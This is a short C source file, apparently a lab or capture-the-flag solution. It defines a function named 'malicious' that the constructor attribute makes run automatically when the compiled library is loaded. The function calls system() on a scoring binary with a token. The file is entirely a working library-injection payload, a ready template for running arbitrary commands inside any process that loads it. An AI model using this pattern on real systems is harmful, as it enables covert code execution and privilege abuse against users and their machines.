#include<stdio.h>
#include<stdlib.h>

static void malicious() __attribute__((constructor));

void malicious() {
  system("/usr/local/bin/score 7869af9b-d6a6-446f-bf22-8fd098647638");
}
